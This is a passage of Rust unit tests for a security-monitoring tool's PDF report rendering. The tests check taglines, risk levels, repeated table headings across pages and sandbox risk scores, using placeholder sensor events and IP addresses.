            generated: chrono::Utc::now(),
            title: "Weekly overview".into(),
            scope: "All sensors".into(),
            summary: ReportSummary { risk_score: 91, risk_level: "critical".into(), ..Default::default() },
            events: vec![ReportEventRow {
                time: "2026-01-01T00:00:00Z".into(),
                sensor: "cowrie".into(),
                src_ip: "198.51.100.7".into(),
                port: "22".into(),
                command: command.clone(),
                ..Default::default()
            }],
            ..Default::default()
        };
        let elements = vec![ELEMENT_COVER.to_string(), ELEMENT_METRICS.to_string(), ELEMENT_EVENT_APPENDIX.to_string()];
        let bytes = render_report_pdf(&data, pdf_theme_light(), PdfBranding::default(), &elements, 10);
        let doc = printpdf::PdfDocument::parse(&bytes, &printpdf::PdfParseOptions::default(), &mut Vec::new())
            .expect("the report PDF reopens");
        let text = doc.extract_text().into_iter().flatten().collect::<Vec<_>>().join(" ");
        assert!(text.contains(TAGLINE), "the tagline stands on the cover");
        assert!(text.contains("CRITICAL"), "a level is always said in a word");
        let squeezed = |value: &str| value.split_whitespace().collect::<String>();
        assert!(squeezed(&text).contains(&squeezed(&command)), "the recorded line is in the report to its last character");
    }
    #[test]
    fn a_table_that_runs_on_says_its_column_heads_on_every_page() {
        let data = ReportData {
            generated: chrono::Utc::now(),
            title: "Tables".into(),
            top_sources: (0..120).map(|i| Kv { key: format!("198.51.100.{i}"), count: 500 - i, ..Default::default() }).collect(),
            operational_alerts: (0..40)
                .map(|i| AlertRecord { message: format!("Made-up alert number {i}."), count: i, acknowledged: i % 2 == 0 })
                .collect(),
            ..Default::default()
        };
        for (element, heads) in
            [(ELEMENT_TOP_SOURCES, vec!["Source IP", "Events"]), (ELEMENT_OPERATIONAL_ALERTS, vec!["State", "Message", "Count"])]
        {
            let bytes = render_report_pdf(&data, pdf_theme_light(), PdfBranding::default(), &[element.to_string()], 0);
            let doc = printpdf::PdfDocument::parse(&bytes, &printpdf::PdfParseOptions::default(), &mut Vec::new())
                .expect("the report PDF reopens");
            let pages: Vec<String> = doc.extract_text().into_iter().map(|page| page.join(" ")).collect();
            assert!(pages.len() >= 2, "{element}: the table runs on to a second page, got {} page(s)", pages.len());
            for (number, text) in pages.iter().enumerate() {
                for head in &heads {
                    assert!(text.contains(head), "{element}: page {} has no column head {head:?}", number + 1);
                }
            }
        }
    }

    #[test]
    fn a_risk_figure_carries_its_level_as_a_label() {
        let run = serde_json::json!({"risk_score": 92, "risk_level": "critical"});
        let figure = sandbox_risk_figure(&run);
        assert_eq!((figure.label, figure.value.as_str(), figure.level.as_deref()), ("Dynamic risk", "92/100", Some("CRITICAL")));
        assert_eq!(level_weight(figure.level.as_deref().unwrap()), Weight::Critical);
        // In a sentence the two still stand together.
        assert_eq!(sandbox_risk_text(&run), "92/100 (CRITICAL)");
        // Not assessed: the words, and no level beside them.
        let unassessed = sandbox_risk_figure(&serde_json::json!({"run_status": "failed"}));
        assert_eq!((unassessed.value.as_str(), unassessed.level), ("Assessment unavailable", None));
        // Both the figure and its level are in the report.
        let bytes = render_sandbox_pdf(&serde_json::json!({"sandbox": run}), chrono::Utc::now(), pdf_theme_light(), PdfBranding::default());
        let doc = printpdf::PdfDocument::parse(&bytes, &printpdf::PdfParseOptions::default(), &mut Vec::new())
            .expect("the report PDF reopens");
        let first = doc.extract_text().into_iter().next().unwrap_or_default().join(" ");
        assert!(first.contains("92/100") && first.contains("CRITICAL"), "the cover says the score and the level");
    }

}
